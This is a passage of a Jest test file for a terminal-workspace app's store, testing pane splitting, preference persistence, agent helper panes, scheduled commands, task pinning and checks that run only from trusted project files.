    await jest.advanceTimersByTimeAsync(500)
    expect(mockSave.mock.calls[0][0].fontSize).toBe(24)
    useTerminalStore.setState({ loaded: false, dirty: false, fontSize: 13 })
    mockLoad.mockResolvedValue({ projects: [], activeProjectId: null, fontSize: 16 })
    await S().load()
    expect(S().fontSize).toBe(16)
  })

  it("restartTerminal swaps in a fresh id in the same slot, keeping its name and directory source", () => {
    S().addProject("/x/app")
    const a = leafIds(S().projects[0].tabs[0].layout)[0]
    S().split(a, "row")
    const b = leafIds(S().projects[0].tabs[0].layout)[1]
    S().renameTerminal(a, "server")
    S().focusTerminal(a)
    S().setStatus(a, "running")
    S().restartTerminal(a)
    const tab = S().projects[0].tabs[0]
    const [fresh, second] = tabLeafIds(tab)
    expect(fresh).not.toBe(a)
    expect(second).toBe(b)
    expect(tab.terminalNames[fresh]).toBe("server")
    expect(tab.terminalNames[a]).toBeUndefined()
    expect(S().cwdFrom[fresh]).toBe(a)
    expect(S().focusedTerminalId).toBe(fresh)
    expect(S().statuses[a]).toBeUndefined()
    expect(mockKill).not.toHaveBeenCalled() // the new pane kills the old session after spawning from its cwd
  })

  it("toggleZoom needs a split; split clears it", () => {
    S().addProject("/x/app")
    const a = leafIds(S().projects[0].tabs[0].layout)[0]
    S().toggleZoom(a)
    expect(S().zoomedId).toBeNull()
    S().split(a, "row")
    S().toggleZoom(a)
    expect(S().zoomedId).toBe(a)
    expect(S().focusedTerminalId).toBe(a)
    S().toggleZoom(a)
    expect(S().zoomedId).toBeNull()
    S().toggleZoom(a)
    S().split(a, "col")
    expect(S().zoomedId).toBeNull()
  })

  it("optionAsMeta is saved and restored; older saves default to off", async () => {
    S().setOptionAsMeta(true)
    await jest.advanceTimersByTimeAsync(500)
    expect(mockSave.mock.calls[0][0].optionAsMeta).toBe(true)
    useTerminalStore.setState({ loaded: false, dirty: false, optionAsMeta: false })
    mockLoad.mockResolvedValue({ projects: [], activeProjectId: null, optionAsMeta: true })
    await S().load()
    expect(S().optionAsMeta).toBe(true)
    useTerminalStore.setState({ loaded: false, dirty: false, optionAsMeta: false })
    mockLoad.mockResolvedValue({ projects: [], activeProjectId: null })
    await S().load()
    expect(S().optionAsMeta).toBe(false)
  })

  it("prefs: setPrefs saves only real changes; load normalizes, older saves get defaults", async () => {
    S().setPrefs({ cursorStyle: "block" }) // already the default
    expect(S().dirty).toBe(false)
    S().setPrefs({ cursorStyle: "bar", lineHeight: 7 })
    expect(S().prefs).toEqual({ ...DEFAULT_PREFS, cursorStyle: "bar" })
    await jest.advanceTimersByTimeAsync(500)
    expect(mockSave.mock.calls[0][0].prefs).toEqual({ ...DEFAULT_PREFS, cursorStyle: "bar" })
    useTerminalStore.setState({ loaded: false, dirty: false, prefs: DEFAULT_PREFS })
    mockLoad.mockResolvedValue({ projects: [], activeProjectId: null, prefs: { notifySound: true, scrollback: 3 } })
    await S().load()
    expect(S().prefs).toEqual({ ...DEFAULT_PREFS, notifySound: true })
    useTerminalStore.setState({ loaded: false, dirty: false, prefs: DEFAULT_PREFS })
    mockLoad.mockResolvedValue({ projects: [], activeProjectId: null })
    await S().load()
    expect(S().prefs).toEqual(DEFAULT_PREFS)
  })

  describe("helper panes", () => {
    const setup = () => {
      S().addProject("/x/app")
      const parent = leafIds(S().projects[0].tabs[0].layout)[0]
      S().addHelper(parent, "h1", "tests")
      return parent
    }
    it("spawn-child inserts the helper next to its parent", () => {
      const parent = setup()
      const tab = S().projects[0].tabs[0]
      expect(tabLeafIds(tab)).toEqual([parent, "h1"])
      expect(tab.terminalNames.h1).toBe("tests")
      expect(S().children[parent]).toEqual(["h1"])
      expect(S().focusedTerminalId).not.toBe("h1")
    })
    it("ignores spawn-child for an unknown parent or an id already present", () => {
      const parent = setup()
      mockKill.mockClear()
      S().addHelper(parent, "h1", "again")
      expect(mockKill).not.toHaveBeenCalled() // live pane: leave it alone
      S().addHelper("nope", "h2", "x")
      expect(mockKill).toHaveBeenCalledWith("h2") // nobody can see it: don't leak the PTY
      expect(leafIds(S().projects[0].tabs[0].layout)).toEqual([parent, "h1"])
      expect(S().children[parent]).toEqual(["h1"])
    })
    it("split uses an explicit new id", () => {
      S().addProject("/x/app")
      const id = leafIds(S().projects[0].tabs[0].layout)[0]
      S().split(id, "col", "fixed")
      expect(leafIds(S().projects[0].tabs[0].layout)).toEqual([id, "fixed"])
    })
    it("closing a parent asks and closes helpers", () => {
      const parent = setup()
      const guard = jest.fn((_ids: string[], close: () => void) => close())
      guard(withHelpers([parent]), () => S().closeTerminal(parent))
      expect(guard.mock.calls[0][0]).toEqual([parent, "h1"])
      expect(S().projects[0].tabs).toHaveLength(0)
      expect(mockKill).toHaveBeenCalledWith(parent)
      expect(mockKill).toHaveBeenCalledWith("h1")
      expect(S().children).toEqual({})
    })
    it("closing a helper leaves its parent and unlinks it", () => {
      const parent = setup()
      S().closeTerminal("h1")
      expect(leafIds(S().projects[0].tabs[0].layout)).toEqual([parent])
      expect(S().children).toEqual({})
    })
    it("spawn-child without a name (null from Rust) inserts the pane", () => {
      const parent = setup()
      expect(() => S().addHelper(parent, "h2", null)).not.toThrow()
      expect(leafIds(S().projects[0].tabs[0].layout)).toEqual([parent, "h2", "h1"])
      expect("h2" in S().projects[0].tabs[0].terminalNames).toBe(false)
    })
    it("an exited helper keeps its pane (output, exit banner) until it is closed", () => {
      const parent = setup()
      S().helperClosed("h1", "exited")
      expect(leafIds(S().projects[0].tabs[0].layout)).toEqual([parent, "h1"])
      expect(mockKill).not.toHaveBeenCalledWith("h1")
      S().helperClosed("h1", "closed")
      expect(leafIds(S().projects[0].tabs[0].layout)).toEqual([parent])
    })
    it("child-closed drops the leaf and ignores unknown ids", () => {
      const parent = setup()
      S().helperClosed("ghost", "closed")
      expect(leafIds(S().projects[0].tabs[0].layout)).toEqual([parent, "h1"])
      S().helperClosed("h1", "closed")
      expect(leafIds(S().projects[0].tabs[0].layout)).toEqual([parent])
      expect(S().children).toEqual({})
      expect(mockKill).toHaveBeenCalledWith("h1")
    })
    it("agentsCanSpawn persists and is pushed to Rust", async () => {
      S().addProject("/x/app")
      const id = S().projects[0].id
      S().setAgentsCanSpawn(id, true)
      expect(mockPrefs).toHaveBeenCalledWith(id, true, undefined)
      await S().flushNow()
      expect(mockSave.mock.calls.at(-1)[0].projects[0].agentsCanSpawn).toBe(true)
    })
    it("reopening an agent workspace from History brings its conversation back", () => {
      useTerminalStore.setState({ closed: [], prs: {} })
      S().addProject("/x/app")
      const p = S().projects[0]
      const pane = tabLeafIds(p.tabs[0])[0]
      S().setAgent(pane, "claude")
      S().closeTab(p.id, p.tabs[0].id)

      const entry = S().closed[0]
      expect(entry.agent).toBe("claude")

      S().reopenClosed(entry)
      const fresh = S().projects[0].tabs.at(-1)!
      // The agent picks the conversation: the session id never leaves Rust.
      expect(S().runOnStart[tabLeafIds(fresh)[0]]).toBe("claude --continue")
      expect(S().closed).toHaveLength(0)
    })

    it("a workspace with no agent reopens as a plain shell", () => {
      useTerminalStore.setState({ closed: [], prs: {} })
      S().addProject("/x/app")
      const p = S().projects[0]
      S().closeTab(p.id, p.tabs[0].id)
      S().reopenClosed(S().closed[0])
      const fresh = S().projects[0].tabs.at(-1)!
      expect(S().runOnStart[tabLeafIds(fresh)[0]]).toBeUndefined()
    })

    it("setPr only re-renders on a real change", () => {
      useTerminalStore.setState({ prs: {} })
      const pr = { number: 7, title: "t", state: "OPEN", mergeable: "MERGEABLE", url: "https://x/7", base: "main", head: "f", checks: { passed: 0, failed: 0, pending: 0 } }
      S().setPr("/x/app", pr)
      const first = S().prs
      S().setPr("/x/app", { ...pr, title: "renamed" })
      expect(S().prs).toBe(first) // same number, same state: nothing the sidebar draws moved
      S().setPr("/x/app", { ...pr, state: "MERGED" })
      expect(S().prs["/x/app"]?.state).toBe("MERGED")
    })

    it("a due schedule opens one tab with its command, and only once", async () => {
      jest.setSystemTime(new Date(2026, 11, 1, 9, 0, 0))
      S().addProject("/x/app")
      const pid = S().projects[0].id
      S().addSchedule({ projectId: pid, name: "Morning", command: "claude", at: "09:00" })
      S().addSchedule({ projectId: pid, name: "Evening", command: "npm test", at: "18:00" })

      useTabStore.setState({ tabs: [{ path: "/app/api-client" }], activeTabPath: "/app/api-client" })
      await runDueSchedules(null, () => {})
      const tabs = S().projects[0].tabs
      expect(tabs.map((t) => t.name)).toEqual(["Terminal 1", "Morning"])
      expect(S().runOnStart[tabLeafIds(tabs[1])[0]]).toBe("claude")
      // Its shell starts only once Workspaces renders it: opened behind the API client.
      expect(useTabStore.getState().tabs.map((t) => t.path)).toEqual(["/app/api-client", "/app/workspaces"])
      expect(useTabStore.getState().activeTabPath).toBe("/app/api-client")
      expect(S().schedules[0].lastRun).toBe(Date.now())

      // A tick a minute later must not open it again.
      jest.setSystemTime(new Date(2026, 11, 1, 9, 1, 0))
      await runDueSchedules(null, () => {})
      expect(S().projects[0].tabs).toHaveLength(2)

      // Saved with the layout and restored on load.
      await S().flushNow()
      expect(mockSave.mock.calls.at(-1)![0].schedules).toHaveLength(2)
      useTerminalStore.setState({ loaded: false, dirty: false, schedules: [] })
      mockLoad.mockResolvedValue({
        projects: [],
        activeProjectId: null,
        schedules: [{ id: "s1", projectId: pid, name: "Morning", command: "claude", at: "09:00" }],
      })
      await S().load()
      expect(S().schedules.map((s) => s.command)).toEqual(["claude"])
    })

    it("a schedule whose project was removed is marked run, not thrown on", async () => {
      jest.setSystemTime(new Date(2026, 11, 1, 9, 0, 0))
      S().addSchedule({ projectId: "gone", name: "x", command: "claude", at: "09:00" })
      await expect(runDueSchedules(null, () => {})).resolves.toBeUndefined()
      expect(S().schedules[0].lastRun).toBe(Date.now())
    })

    it("an interval schedule fires once per interval, however long the app was away", async () => {
      jest.setSystemTime(new Date(2026, 11, 1, 9, 0, 0))
      S().addProject("/x/app")
      const pid = S().projects[0].id
      S().addSchedule({ projectId: pid, name: "Poll", command: "git fetch", at: "", every: 30 })
      await runDueSchedules(null, () => {})
      expect(S().projects[0].tabs).toHaveLength(2) // the project's own tab, then this one

      jest.setSystemTime(new Date(2026, 11, 1, 9, 10, 0))
      await runDueSchedules(null, () => {})
      expect(S().projects[0].tabs).toHaveLength(2) // not due yet

      // Asleep for three hours: one run is owed, not six.
      jest.setSystemTime(new Date(2026, 11, 1, 12, 0, 0))
      await runDueSchedules(null, () => {})
      expect(S().projects[0].tabs).toHaveLength(3)
    })

    it("keeps the last runs of a schedule, newest last", () => {
      S().addSchedule({ projectId: "p", name: "x", command: "npm test", at: "09:00" })
      const id = S().schedules[0].id
      for (let i = 0; i < LOG_KEEP + 5; i++) S().appendScheduleRun(id, { at: i, code: i })
      const log = S().schedules[0].log!
      expect(log).toHaveLength(LOG_KEEP)
      expect(log[0].at).toBe(5)
      expect(log[log.length - 1].at).toBe(LOG_KEEP + 4)
    })

    it("a scheduled pane's first finished command becomes that run's result", () => {
      S().addProject("/x/app")
      const pid = S().projects[0].id
      S().addSchedule({ projectId: pid, name: "Tests", command: "npm test", at: "09:00" })
      const id = S().schedules[0].id
      const pane = S().newTab(pid, "Tests", { run: "npm test" })!
      watchSchedulePane(pane, id)
      S().setStatus(pane, "idle", undefined, { code: 2, ms: 1234 })
      expect(S().schedules[0].log).toEqual([{ at: Date.now(), code: 2, ms: 1234 }])
      // Only the first: the user's own commands in that tab are not the schedule's result.
      S().setStatus(pane, "idle", undefined, { code: 0, ms: 5 })
      expect(S().schedules[0].log).toHaveLength(1)
    })

    it("load pushes every project's preference to Rust", async () => {
      useTerminalStore.setState({ loaded: false })
      mockLoad.mockResolvedValue({ projects: [{ id: "p1", path: "/a", name: "a", collapsed: false, tabs: [], activeTabId: null, agentsCanSpawn: true }, { id: "p2", path: "/b", name: "b", collapsed: false, tabs: [], activeTabId: null }], activeProjectId: "p1" })
      await S().load()
      expect(mockPrefs).toHaveBeenCalledWith("p1", true, undefined)
      expect(mockPrefs).toHaveBeenCalledWith("p2", false, undefined)
    })
  })
  describe("task pinning", () => {
    it("pins and unpins a task tab, and leaves a plain tab alone", async () => {
      S().addProject("/x/a")
      const id = S().projects[0].id
      S().newTab(id, "task", { task: { managed: true } })
      S().newTab(id, "plain")
      const [task, plain] = S().projects[0].tabs.slice(-2)

      S().setTaskPinned(id, task.id, true)
      expect(S().projects[0].tabs.find((t) => t.id === task.id)!.task).toEqual({ managed: true, pinned: true })
      S().setTaskPinned(id, task.id, false)
      // Unpinning drops the key rather than storing false.
      expect(S().projects[0].tabs.find((t) => t.id === task.id)!.task).toEqual({ managed: true })

      // A tab that is not a task has nothing to pin.
      S().setTaskPinned(id, plain.id, true)
      expect(S().projects[0].tabs.find((t) => t.id === plain.id)!.task).toBeUndefined()
      await jest.advanceTimersByTimeAsync(500)
    })
  })

  describe("checks", () => {
    const withCheck = serializeProjectConfig({
      version: 1,
      commands: [{ name: "Tests", command: "npm test", check: true }, { name: "Dev", command: "npm run dev" }],
    })

    /** A project with one worktree task tab, and a repo file holding one check. */
    const setup = async () => {
      S().addProject("/x/a")
      const id = S().projects[0].id
      S().newTab(id, "task", { worktree: { path: "/x/a.worktrees/task", branch: "task" }, task: { managed: true } })
      mockFileRead.mockResolvedValue(withCheck)
      await S().loadProjectFile(id)
      return { id, tabId: S().projects[0].tabs.at(-1)!.id }
    }

    it("runs nothing from a file the user has not trusted", async () => {
      const { id, tabId } = await setup()
      await S().runChecks(id, tabId)
      expect(mockCheck).not.toHaveBeenCalled()
      expect(S().checks[tabId]).toBeUndefined()
    })

    it("runs only the commands marked as checks, in the task's own folder", async () => {
      const { id, tabId } = await setup()
      await S().trustProjectFile(id, S().projectFiles[id].text)
      mockCheck.mockResolvedValue({ code: 1, ms: 90, tail: "1 failing", timedOut: false })
      await S().runChecks(id, tabId)
      expect(mockCheck).toHaveBeenCalledTimes(1)
      expect(mockCheck).toHaveBeenCalledWith("/x/a.worktrees/task", "npm test")
      expect(S().checks[tabId]).toEqual([
        { name: "Tests", code: 1, ms: 90, tail: "1 failing", timedOut: undefined, at: expect.any(Number) },
      ])
      // The flag is cleared even though a check failed.
      expect(S().checksRunning[tabId]).toBeUndefined()
    })

    it("keeps a check that could not start as a failure, not a thrown call", async () => {
      const { id, tabId } = await setup()
      await S().trustProjectFile(id, S().projectFiles[id].text)
      mockCheck.mockRejectedValue(new Error("that folder is gone"))
      await expect(S().runChecks(id, tabId)).resolves.toBeUndefined()
      expect(S().checks[tabId][0]).toMatchObject({ code: -1, tail: "that folder is gone" })
    })

    it("a pane finishing runs them only for a project that asked", async () => {
      const { id, tabId } = await setup()
      await S().trustProjectFile(id, S().projectFiles[id].text)
      const pane = tabLeafIds(S().projects[0].tabs.at(-1)!)[0]
      S().setStatus(pane, "done")
      await jest.advanceTimersByTimeAsync(0)
      expect(mockCheck).not.toHaveBeenCalled()

      S().setRunChecksOnDone(id, true)
      S().setStatus(pane, "running")
      S().setStatus(pane, "done")
      await jest.advanceTimersByTimeAsync(0)
      expect(mockCheck).toHaveBeenCalledWith("/x/a.worktrees/task", "npm test")
      expect(S().checks[tabId]).toHaveLength(1)
    })
  })
})
